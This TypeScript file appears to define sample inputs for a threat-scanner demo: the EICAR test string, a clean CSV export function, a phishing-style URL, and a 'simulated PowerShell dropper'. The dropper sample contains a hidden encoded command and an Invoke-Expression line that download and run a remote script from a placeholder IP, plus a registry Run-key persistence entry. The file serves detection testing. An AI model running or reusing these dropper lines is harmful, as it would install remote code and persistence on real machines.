export interface SamplePreset {
  id: string;
  title: string;
  mode: 'script' | 'url';
  label: string;
  content: string;
}

export const SAMPLE_PRESETS: SamplePreset[] = [
  {
    id: 'eicar',
    title: 'Uji Standar EICAR',
    mode: 'script',
    label: 'eicar-test-signature.txt',
    content:
      'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*',
  },
  {
    id: 'ps-dropper',
    title: 'Simulasi Dropper PowerShell',
    mode: 'script',
    label: 'invoice-update-loader.ps1',
    content: `# Simulasi pola skrip dropper untuk pengujian deteksi statis & AI
$target = "http://198.51.100.42/payload/stage2.ps1"
powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADQAMgAvAHAAYQB5AGwAbwBhAGQALgBwAHMAMQAnACkA
reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v UpdaterSvc /t REG_SZ /d "C:\\ProgramData\\updater.exe" /f
Invoke-Expression (New-Object Net.WebClient).DownloadString($target)`,
  },
  {
    id: 'clean-script',
    title: 'Skrip Utilitas Bersih',
    mode: 'script',
    label: 'format-report.ts',
    content: `export interface InvoiceRow {
  id: string;
  customer: string;
  amount: number;
}

export function exportInvoicesToCsv(rows: InvoiceRow[]): string {
  const header = ['ID', 'Pelanggan', 'Nominal'].join(',');
  const body = rows.map((row) =>
    [row.id, JSON.stringify(row.customer), row.amount.toFixed(2)].join(',')
  );
  return [header, ...body].join('\\n');
}`,
  },
  {
    id: 'phish-url',
    title: 'Simulasi URL Phishing',
    mode: 'url',
    label: 'Tautan Phishing',
    content: 'http://secure-login.verify-account.example.top/auth/signin?redirect=wallet',
  },
];
